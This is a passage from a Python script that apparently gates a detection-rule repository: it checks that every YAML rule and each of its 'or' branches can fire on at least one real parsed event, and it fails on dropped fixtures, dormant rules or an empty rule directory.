    # Gap-hunt finding (2026-08-26): a fixture that parses to None contributes
    # zero fields to the ground truth but used to vanish silently from the
    # 'has fixture' accounting, leaving a false coverage claim for its
    # parser's fields. Same class as a missing FIXTURES entry: fail the gate.
    if dropped:
        print(f"[FAIL] fixture(s) parsed to None instead of producing an event: "
              f"{[f'{st}[{i}]' for st, i in dropped]} -- those fields are NOT in "
              f"the ground truth, so any rule relying on them would look "
              f"satisfiable while never firing. Fix the fixture (mirror the "
              f"parser's own test input) before this can pass.")
        return 1
    # Global sets, kept only to write precise diagnostics.
    all_paths: set[str] = set()
    all_pairs: set = set()
    for e in events:
        all_paths |= set(e)
        all_pairs |= {(k, v) for k, v in e.items()
                      if isinstance(v, (str, int, float, bool)) or v is None}

    dormant: list[tuple[str, list[str]]] = []
    for path in sorted(RULES_DIR.glob("*.yml")):
        rule = yaml.safe_load(path.read_text(encoding="utf-8"))
        if not rule:
            continue
        # P2.7: satisfiability is PER EVENT. A rule fires on events matching its
        # equality selection; for a stateful rule it must ALSO have group_by/
        # distinct_field present on those same events, or it can never count. The
        # old global-union check missed this: it passed a rule whose group/distinct
        # field is only ever produced by a DIFFERENT class than the rule matches.
        # 2026-11-20: per way the condition can be true (rule_alternatives), so `or`/`not`
        # conditions are judged on the selections that must actually hold together.
        alternatives = rule_alternatives(rule)
        dead = dead_alternatives(alternatives, events)
        if path.name in UNFED_BRANCHES:
            value, why = UNFED_BRANCHES[path.name]
            unfed = [a for a in dead if value in a[0]]
            if not unfed:
                dormant.append((rule.get("title", path.name),
                                [f"the `or` branch with {value} has an event now: delete it from UNFED_BRANCHES"]))
                continue
            print(f"[NOTE] {path.name}: no parser feeds its `or` branch with {value[0]} {value[1]}: {why}")
            dead = [a for a in dead if a not in unfed]
        if not dead:
            continue
        # Diagnostics describe the dead alternative that got furthest (most events matching its equality pairs).
        equality, path_only = max(dead, key=lambda a: sum(_event_matches(e, a[0]) for e in events))
        matching = [e for e in events if _event_matches(e, equality)]

        # Build a precise reason.
        problems = [f"{k}={v!r} never produced by any parser" for k, v in equality
                    if (k, v) not in all_pairs]
        problems += [f"{f} path never populated by any parser" for f in path_only
                     if f not in all_paths]
        if not problems:
            # Every piece is producible in isolation, but not TOGETHER on one event.
            if not matching:
                problems.append("no real event matches this rule's equality "
                                "selection (values produced, but never together)")
            else:
                miss = sorted({f for f in path_only
                               if not any(f in e for e in matching)})
                problems.append(
                    f"events matching this rule never carry {miss} "
                    f"(group_by/distinct_field on a field the matched class "
                    f"doesn't emit -- rule would silently never count)")
        dormant.append((rule.get("title", path.name), problems))

    if dormant:
        print("[FAIL] rules, or `or` branches of a rule, that can NEVER fire on real data (no single real "
              "event both matches them AND carries the fields the rule needs to count):")
        for title, problems in dormant:
            print(f"  - {title!r}:")
            for p in problems:
                print(f"      {p}")
        return 1

    # Non-zero floor. Every check above is vacuously true over an empty rule
    # set, and the event-side numbers below stay large and convincing while
    # zero rules were actually examined -- pointed at an empty RULES_DIR this
    # printed "[OK] all 0 rules are satisfiable ... (32 events, 83 paths, 297
    # (path,value) pairs checked)" and exited 0. Same blind spot as
    # eval/attack/fire_check.py's, and the same one-line fix.
    checked = len(list(RULES_DIR.glob("*.yml")))
    if not checked:
        print(f"[FAIL] ZERO rule files were checked in {RULES_DIR} -- the anti-dormancy "
              f"gate passed without examining a single rule. Every check above is "
              f"vacuously true over an empty set; the event-side counts below say "
              f"nothing about rule coverage.")
        return 1

    print(f"[OK] all {checked} rules, each `or` branch of theirs included (but for the "
          f"{len(UNFED_BRANCHES)} noted), are satisfiable by a "
          f"real event that both matches them and carries their group/distinct "
          f"fields ({len(events)} events, {len(all_paths)} paths, "
          f"{len(all_pairs)} (path,value) pairs checked)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
